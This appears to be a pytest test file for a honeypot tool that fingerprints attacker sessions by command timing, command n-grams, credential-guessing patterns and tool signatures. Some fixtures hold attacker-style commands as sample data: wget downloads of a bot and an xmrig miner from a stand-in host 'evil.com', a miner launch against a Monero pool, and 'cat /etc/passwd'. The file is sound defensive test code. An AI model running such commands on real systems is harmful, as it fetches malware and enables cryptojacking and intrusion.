"""Tests for the BehavioralFingerprinter."""

import sys
import os
import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from analysis.behavioral import BehavioralFingerprinter, AttackerProfile


@pytest.fixture
def fp():
    return BehavioralFingerprinter()


def _make_session(
    ip="10.0.0.1", service="ssh", commands=None, credentials=None, timestamps=None
):
    cmds = []
    if commands:
        for i, cmd in enumerate(commands):
            ts = (
                timestamps[i]
                if timestamps and i < len(timestamps)
                else f"2024-01-01T00:00:{i:02d}"
            )
            cmds.append({"command": cmd, "timestamp": ts})

    creds = []
    if credentials:
        for u, p in credentials:
            creds.append(
                {"username": u, "password": p, "timestamp": "2024-01-01T00:00:00"}
            )

    return {
        "source_ip": ip,
        "target_service": service,
        "commands_executed": cmds,
        "credentials_attempted": creds,
        "threat_score": 5,
    }


# --- Timing classification ---


def test_automated_timing(fp):
    # Very fast, regular intervals (every 50ms)
    timestamps = [
        "2024-01-01T00:00:00.000",
        "2024-01-01T00:00:00.050",
        "2024-01-01T00:00:00.100",
        "2024-01-01T00:00:00.150",
        "2024-01-01T00:00:00.200",
    ]
    result = fp.analyze_timing(
        [{"command": f"cmd{i}", "timestamp": ts} for i, ts in enumerate(timestamps)]
    )
    assert result["classification"] == "automated"
    assert result["avg_interval_ms"] < 200


def test_human_timing(fp):
    # Slower, irregular intervals
    timestamps = [
        "2024-01-01T00:00:00",
        "2024-01-01T00:00:03",
        "2024-01-01T00:00:08",
        "2024-01-01T00:00:10",
        "2024-01-01T00:00:18",
    ]
    result = fp.analyze_timing(
        [{"command": f"cmd{i}", "timestamp": ts} for i, ts in enumerate(timestamps)]
    )
    assert result["classification"] in ("human", "semi_automated")
    assert result["avg_interval_ms"] > 1000


def test_insufficient_commands(fp):
    result = fp.analyze_timing(
        [{"command": "whoami", "timestamp": "2024-01-01T00:00:00"}]
    )
    assert result["classification"] == "unknown"


# --- N-gram fingerprints ---


def test_ngram_hash_deterministic(fp):
    commands = ["whoami", "id", "cat /etc/passwd", "uname -a", "ls"]
    hash1 = fp.compute_ngram_hash(commands)
    hash2 = fp.compute_ngram_hash(commands)
    assert hash1 == hash2


def test_ngram_hash_different_for_different_commands(fp):
    hash1 = fp.compute_ngram_hash(["whoami", "id", "ls"])
    hash2 = fp.compute_ngram_hash(["wget", "chmod", "bash"])
    assert hash1 != hash2


def test_similarity_same_commands(fp):
    cmds = ["whoami", "id", "cat /etc/passwd", "uname -a", "ls"]
    sim = fp.compute_similarity("", cmds, cmds)
    assert sim == 1.0


def test_similarity_different_commands(fp):
    cmds1 = ["whoami", "id", "cat /etc/passwd"]
    cmds2 = ["wget", "chmod", "bash"]
    sim = fp.compute_similarity("", cmds1, cmds2)
    assert sim == 0.0


def test_similarity_partial_overlap(fp):
    cmds1 = ["whoami", "id", "cat /etc/passwd", "ls", "ps"]
    cmds2 = ["whoami", "id", "cat /etc/passwd", "wget", "chmod"]
    sim = fp.compute_similarity("", cmds1, cmds2)
    assert 0 < sim < 1


# --- Credential patterns ---


def test_dictionary_attack(fp):
    creds = [(f"root", f"pass{i}") for i in range(10)]
    result = fp.classify_credential_pattern(creds)
    assert result == "dictionary"


def test_spray_attack(fp):
    creds = [(f"user{i}", "password") for i in range(10)]
    result = fp.classify_credential_pattern(creds)
    assert result == "spray"


def test_targeted_attack(fp):
    creds = [("admin", "specific_password")]
    result = fp.classify_credential_pattern(creds)
    assert result == "targeted"


def test_empty_credentials(fp):
    result = fp.classify_credential_pattern([])
    assert result == "unknown"


# --- Tool identification ---


def test_identify_mirai(fp):
    commands = [
        "/bin/busybox MIRAI",
        "cat /proc/mounts",
        "cd /tmp; wget http://evil.com/bot",
    ]
    tool, confidence = fp.identify_tool(commands)
    assert tool == "Mirai"
    assert confidence > 0.3


def test_identify_cryptominer(fp):
    commands = [
        "wget http://evil.com/xmrig",
        "chmod +x xmrig",
        "nohup ./xmrig --donate-level 1 -o stratum+tcp://pool.monero.com:3333",
    ]
    tool, confidence = fp.identify_tool(commands)
    assert tool == "Cryptominer"
    assert confidence > 0.3


def test_identify_unknown(fp):
    commands = ["echo hello"]
    tool, confidence = fp.identify_tool(commands)
    assert confidence < 0.3 or tool == "unknown"


# --- Full fingerprinting ---


def test_fingerprint_session_creates_profile(fp):
    session = _make_session(
        commands=["whoami", "id", "cat /etc/passwd"],
        timestamps=[
            "2024-01-01T00:00:00",
            "2024-01-01T00:00:03",
            "2024-01-01T00:00:08",
        ],
        credentials=[("root", "root"), ("root", "toor")],
    )
    profile = fp.fingerprint_session(session)
    assert isinstance(profile, AttackerProfile)
    assert profile.ip_address == "10.0.0.1"
    assert profile.session_count == 1
    assert profile.total_commands == 3


def test_fingerprint_updates_existing_profile(fp):
    session1 = _make_session(commands=["whoami"])
    session2 = _make_session(commands=["id", "ls"])

    fp.fingerprint_session(session1)
    profile = fp.fingerprint_session(session2)

    assert profile.session_count == 2
    assert profile.total_commands == 3


def test_get_profile(fp):
    fp.fingerprint_session(_make_session(ip="10.0.0.5", commands=["whoami"]))
    profile = fp.get_profile("10.0.0.5")
    assert profile is not None
    assert profile.ip_address == "10.0.0.5"

    assert fp.get_profile("99.99.99.99") is None
